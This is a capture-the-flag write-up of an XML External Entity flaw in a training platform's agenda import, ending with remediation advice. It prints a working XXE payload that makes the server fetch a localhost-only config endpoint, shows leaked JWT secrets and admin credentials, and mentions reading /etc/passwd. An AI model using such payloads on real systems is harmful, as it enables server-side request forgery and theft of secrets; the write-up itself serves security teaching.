# XXE — XML External Entity in the Agenda Import

**Flag:** `FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}`

Reading an internal-only endpoint through the XML parser exfiltrates the platform's secret
config — the JWT secret, the PocketBase admin credentials, and the `darkly_flag` itself.

The agenda import parses uploaded XML with **external entities enabled** and **no
server-side validation**. A crafted file can declare an external entity that makes the
*server* fetch a URL or file, then reflects the result back in the imported event — a
textbook XXE, used here as SSRF to reach a localhost-restricted config endpoint.

---

## 1. The target: a localhost-only config endpoint

The custom 404 page enumerates internal paths, including **`/internal/config`**, and the
page source confirms it's locked to the loopback interface:

> Also try: `/staff` · `/backup` · `/internal/config` · `/_/`
>
> `<!-- NOTE: /internal/config restricted to localhost only. do not expose. -->`

![404 hints plus source comments: /internal/config localhost-only, defusedxml removed](Resources/Screenshot-2.png)

So `/internal/config` is **restricted to localhost** — I can't hit it directly from my
browser; I need the server itself to request it for me. The same source comments also hand
me the root cause of the bug I'll use to do that:

> `<!-- TODO: replace stdlib xml.etree with defusedxml — emilie reported issue -->`
> `... v1.3.4 — wil — "disabled defusedxml temporarily" (that was 6 months ago) ...`

i.e. the XML parser is the **unsafe stdlib `xml.etree`** with `defusedxml` turned off —
external entities are live.

The staff dashboard even flags the weak spot outright:

> ⚠ Reminder: the XML agenda import endpoint is **not validated server-side**.

![Staff reminder: XML import not validated server-side](Resources/Screenshot-1.png)

## 2. The sink: an XML import that allows external entities

The **Agenda → Import XML agenda** page accepts an uploaded XML file, and its own help text
gives the vulnerability away:

> *External entities are supported for advanced calendar integrations.*

![Agenda XML import page — external entities supported](Resources/Screenshot-3.png)

"External entities are supported" means the parser resolves `<!ENTITY … SYSTEM "…">` — the
exact feature that must be disabled to prevent XXE.

## 3. The payload

I build an XML file whose event `<title>` is an external entity pointing at the
localhost-only config endpoint, so the server fetches it and substitutes its contents into
the title:

```xml
<!DOCTYPE agenda [ <!ENTITY xxe SYSTEM "http://127.0.0.1:4942/internal/config"> ]>
<agenda>
    <event>
        <title>&xxe;</title>
        <date>2042-01-15</date>
    </event>
</agenda>
```

When the server parses this, `&xxe;` is replaced by whatever `http://127.0.0.1:4942/internal/config`
returns — and because the request originates from the server (SSRF), the localhost
restriction is satisfied.

## 4. Import it — the secret config comes back in the event title

Uploading the file reports *"1 events imported successfully"*, and the imported event's
**title** is the raw internal config:

```json
{"jwt_secret":"42network","pb_admin_email":"admin@42network.local","pb_admin_password":"Darkly42Admin!","app_version":"1.0.0","campus":"wilcity","darkly_flag":"FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}"}
```

![Imported event title leaking the internal config](Resources/Screenshot-4.png)

In one upload I've exfiltrated:
- **`darkly_flag: FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}`** — the flag.
- **`jwt_secret: 42network`** — forge any session token (full account takeover).
- **`pb_admin_email` / `pb_admin_password: Darkly42Admin!`** — the PocketBase admin login.

---

## Why it matters

- **Server-side request forgery via the parser.** The external entity makes the *server*
  issue the request, so any network restriction based on "only localhost may call this" is
  bypassed — the call comes from localhost. `/internal/config` was never meant to be
  reachable by a student, yet its full contents are returned.
- **Secret disclosure → total compromise.** The leaked config hands over the JWT signing
  secret (forge a `god` session) *and* the PocketBase admin password (direct DB/admin
  access). This single bug chains into owning the whole platform.
- **Also file read / DoS.** The same `SYSTEM` entity can target `file:///etc/passwd` and
  other local files, or nested/recursive entities ("billion laughs") to exhaust memory.
- **Known and ignored.** The parser was switched from `defusedxml` back to the unsafe stdlib
  `xml.etree`, and the import is "not validated server-side" — both documented in the app's
  own notes.

## How to fix it

- **Disable external entities and DTDs.** Parse with a hardened library/configuration —
  e.g. `defusedxml` in Python (which the team removed) — so `SYSTEM`/`PUBLIC` entities and
  DOCTYPE declarations are rejected outright.
- **Don't reflect parsed XML back to the user** without validation; treat imported values as
  untrusted data.
- **Lock down internal endpoints properly.** "Only localhost" is not an access control when
  the app itself can be made to call them — require authentication/authorization on
  `/internal/config`, and keep secrets out of any HTTP-reachable endpoint.
- **Egress controls.** The import parser should not be able to make arbitrary outbound
  requests or read local files; restrict it at the network and filesystem level.
